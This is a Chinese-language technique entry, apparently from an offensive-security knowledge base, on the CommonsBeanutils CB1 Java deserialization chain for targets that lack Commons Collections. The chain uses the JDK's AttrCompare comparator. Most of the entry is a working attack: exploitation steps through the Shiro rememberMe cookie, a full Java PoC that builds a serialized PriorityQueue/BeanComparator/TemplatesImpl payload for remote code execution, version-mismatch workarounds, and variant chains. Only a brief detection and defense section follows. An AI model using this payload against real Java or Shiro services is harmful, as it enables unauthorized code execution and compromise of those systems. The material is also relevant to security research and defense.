---
id: web-java-deser-commonsbeanutils-cb1-attrompare-no-commonscollections
title: CommonsBeanutils CB1 链在无 Commons Collections 环境：BeanComparator 双参构造换 AttrCompare 比较器
type: scenario
domain: web
path: web/java/deserialization/comparator
technique: cb1-beancomparator-attrompare-no-commonscollections
aliases:
- CB1 无 CC 依赖
- BeanComparator AttrCompare
- Shiro CB 链
- ComparableComparator 缺失
tags:
- java
- deserialization
- gadget
- commons-beanutils
- cb1
- beancomparator
- attrompare
- priorityqueue
- templatesimpl
- shiro
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V702
  verified_at: '2026-11-13T20:56:57+08:00'
  notes: 已对照原文与全部27张图核对：BeanComparator.compare 调 PropertyUtils.getProperty（图21）、TemplatesImpl.getOutputProperties→newTransformer（图20）、单参构造触发 ComparableComparator 加载失败日志（图23）、双参 AttrCompare 后 CB 链计算器弹出（图24）、ShiroCC3+CC2+CC6 与 ShiroBC 两调用图（图25）、serialVersionUID 不匹配日志（图26）、CB 1.8.3/1.9.2 版本（图16/27）均与原文/截图一致。源码复核：commons-beanutils 1.8.3/1.9.2 BeanComparator 无参构造 this(null)→单参构造→ComparableComparator.getInstance()（CC 类），单参构造在无 CC 目标即反序列化失败，双参构造传 AttrCompare 可规避——dedup_review 理由成立（与基线的差异真实存在，基线 PoC 的 new BeanComparator() 同样默认携带 ComparableComparator）；JDK8 javap 确认 com.sun.org.apache.xml.internal.security.c14n.helper.AttrCompare implements Comparator+Serializable，TemplatesImpl._bytecodes 为 byte[][]、_tfactory 为 transient 且存在 readObject。未验证点：未在本机复跑 PoC；原文未标 commons-beanutils 受影响版本（1.8.3/1.9.2 仅为环境），affected_versions 未设置；frontmatter 无 sources/source_url。
---

## 一句话结论

当目标 classpath 只有 commons-beanutils（如 Shiro 自带的 CB 1.8.3）而没有 commons-collections 时，`BeanComparator` 无参/单参构造默认引用的 `ComparableComparator`（CC 3.x 类）无法加载；改用双参构造 `new BeanComparator("outputProperties", new AttrCompare())`，其中 `com.sun.org.apache.xml.internal.security.c14n.helper.AttrCompare` 是 JDK 内部 XML 安全包里同时实现 `Comparator` 与 `Serializable` 的类，即可让 `PriorityQueue → BeanComparator.compare → PropertyUtils.getProperty → TemplatesImpl.getOutputProperties → newTransformer` 的 CB1 链在零 CC 依赖下打通反序列化 RCE。

## 原理

- CB1 链的核心：`PriorityQueue.readObject()` 重建堆时调用 `comparator.compare()`；`BeanComparator.compare(o1,o2)` 在 `property` 非空时对元素执行 `PropertyUtils.getProperty(o, property)`，即反射调用 `o.get<Property>()`。把 `property` 设为 `outputProperties`、队列元素设为 `TemplatesImpl`，就会进入 `TemplatesImpl.getOutputProperties()` → `newTransformer()` → `getTransletInstance()` → `defineTransletClasses()` → `TransletClassLoader.defineClass()` 执行 `_bytecodes` 中的恶意字节码。
- 坑一：`BeanComparator(String property)` 的单参构造内部是 `this(property, ComparableComparator.getInstance())`，其中 `ComparableComparator` 位于 `org.apache.commons.collections.comparators`。在只有 commons-beanutils 的环境里，反序列化读到这个字段时类名无法解析，报 `Unable to load class named [org.apache.commons.collections.comparators.ComparableComparator]`，链在进入 `compare` 之前就失败。
- 解法：使用双参构造 `BeanComparator(String property, Comparator comparator)` 显式传入目标环境可加载的 Comparator。原文通过“所有 Comparator 实现 ∩ 所有 Serializable 实现”交集筛选，选择 JDK 内部 Xalan/XML 安全包的 `com.sun.org.apache.xml.internal.security.c14n.helper.AttrCompare`：它实现 `Comparator`，可序列化，且 JDK 8 自带，无需任何第三方依赖。
- 坑二：直接用 `BeanComparator` 构造 `PriorityQueue` 并 `add` 元素时，`add` → `siftUp` → `compare` 会在生成阶段就触发一次 getter/字节码加载（本地先执行命令或报错）。原文的构造顺序是：先用 `TransformingComparator(new ConstantTransformer<>(1))`（构造机 classpath 里的 commons-collections4，仅用于生成阶段）作为临时 comparator 完成两次 `add`，再反射把 `PriorityQueue.comparator` 字段替换为 `BeanComparator` 后序列化；目标端流中只出现最终的 `BeanComparator` 与 `AttrCompare`。
- 坑三：ysoserial 生成的 CB1 载荷可能因 `serialVersionUID` 不匹配而失败（原文：ysoserial 使用 commons-beanutils 1.9.2，目标为 1.8.3，`BeanComparator` 的 stream classdesc serialVersionUID 与本地类不一致）。应按目标 CB 版本生成/编译载荷，而不是直接套用默认 ysoserial 输出。
- `TemplatesImpl` 反序列化时其 `readObject` 会把 `_tfactory` 初始化为 `TransformerFactoryImpl`，但原文仍显式设置 `_name`/`_bytecodes`/`_tfactory` 以保证本地构造与目标行为一致。

## 触发条件

- 目标存在 Java 原生反序列化入口（本文场景为 Shiro rememberMe，默认/弱密钥可加密）。
- classpath 有 commons-beanutils（原文 Shiro sample 内置 1.8.3），且没有 commons-collections（否则标准 CB1/CC 均可直接用）。
- 目标 JDK 可访问内部 Xalan `TemplatesImpl` 与 XML 安全包的 `AttrCompare`（JDK 8 默认可用；高版本模块封装后需换外部 Xalan 或其它 sink/comparator）。
- 反序列化入口未过滤 `PriorityQueue`/`BeanComparator`/`TemplatesImpl`/`AttrCompare`。

## 利用步骤

1. 生成继承 `AbstractTranslet` 的恶意类，静态块执行命令，取 `.class` 字节码。
2. 构造 `TemplatesImpl`：`_name` 非空、`_bytecodes = new byte[][]{evilBytes}`、`_tfactory = new TransformerFactoryImpl()`。
3. `BeanComparator beanComparator = new BeanComparator("outputProperties", new AttrCompare());`
4. 用一个不会在构造期触发链的临时 comparator（如 `TransformingComparator(new ConstantTransformer<>(1))`）创建 `PriorityQueue`，依次 `add(templates)`、`add(2)`。
5. 反射把 `PriorityQueue.comparator` 字段替换为 `beanComparator`。
6. 序列化 `PriorityQueue`；在 Shiro 场景按 rememberMe 格式加密后投递，观察命令执行。
7. 若载荷来自 ysoserial，核对目标 CB 版本与 serialVersionUID，不匹配则改用与目标版本一致的 CB 依赖重新生成。

## PoC

```java
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import com.sun.org.apache.xml.internal.security.c14n.helper.AttrCompare;
import org.apache.commons.beanutils.BeanComparator;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.ConstantTransformer;

import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.PriorityQueue;

public class ShiroCB {
    public static void main(String[] args) throws Exception {
        TemplatesImpl templates = new TemplatesImpl();
        setField(templates, "_name", "aaa");
        setField(templates, "_bytecodes", new byte[][]{Files.readAllBytes(Paths.get("Demo.class"))});
        setField(templates, "_tfactory", new TransformerFactoryImpl());

        // 关键：双参构造，comparator 用 JDK 自带且可序列化的 AttrCompare，避免 CC 的 ComparableComparator
        BeanComparator beanComparator = new BeanComparator("outputProperties", new AttrCompare());

        // 构造期用无害 comparator，防止 add 时就触发链
        TransformingComparator tmp = new TransformingComparator(new ConstantTransformer<>(1));
        PriorityQueue queue = new PriorityQueue<>(tmp);
        queue.add(templates);
        queue.add(2);

        // 反射换回 BeanComparator 后序列化
        setField(queue, "comparator", beanComparator);

        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        try (ObjectOutputStream oos = new ObjectOutputStream(bos)) {
            oos.writeObject(queue);
        }
        Files.write(Paths.get("ser.bin"), bos.toByteArray());
    }

    static void setField(Object o, String name, Object v) throws Exception {
        Field f;
        try { f = o.getClass().getDeclaredField(name); }
        catch (NoSuchFieldException e) { f = o.getClass().getSuperclass().getDeclaredField(name); }
        f.setAccessible(true);
        f.set(o, v);
    }
}
```

```text
# 链：
# PriorityQueue.readObject -> heapify -> siftDownUsingComparator
#   -> BeanComparator.compare(templates, 2)
#     -> PropertyUtils.getProperty(templates, "outputProperties")
#       -> TemplatesImpl.getOutputProperties -> newTransformer
#         -> defineTransletClasses -> defineClass -> <clinit>
```

## 变体与关联

- 变体：`AttrCompare` 可换成其它“Comparator + Serializable 且目标 classpath 自带”的类（原文用 Comparator/Serializable 交集脚本筛选，如 `BooleanComparator`、`FixedOrderComparator` 等，但需注意其依赖与可用性）。
- 变体：`BeanComparator` 的 property 可换成其它危险 getter（如 `connection` 类属性转 JNDI），元素相应替换。
- 关联：[[web-java-deser-commonsbeanutils-cb1-beancomparator-priorityqueue]]（CB1 基线与默认 `ComparableComparator` 依赖说明）、[[web-java-deser-beancomparator-oraclecachedrowset-getconnection-jndi]]（换 getter 的 CB 变体）、[[web-java-deserialization-external-xalan-templatesimpl-sink]]（高版本 JDK 换外部 Xalan sink）。
- 边界：JDK 17+ 内部 Xalan 与 XML 安全包被模块封装时，`TemplatesImpl`/`AttrCompare` 的反射与加载可能不可用；目标 CB 版本与载荷 serialVersionUID 不匹配会直接抛 `InvalidClassException`。

## 检测与防御

- 检测：反序列化流中出现 `PriorityQueue` + `BeanComparator` + `AttrCompare` + `TemplatesImpl`；异常栈出现 `ComparableComparator` 类名解析失败（探测/失败尝试）或 `local class incompatible`（版本不匹配）。
- 防御：升级 commons-beanutils 并移除不必要依赖；JEP 290 `ObjectInputFilter` 白名单拒绝 `PriorityQueue`/`BeanComparator`/`TemplatesImpl`；Shiro 升级并配置强随机密钥；限制内部 Xalan 可达性。
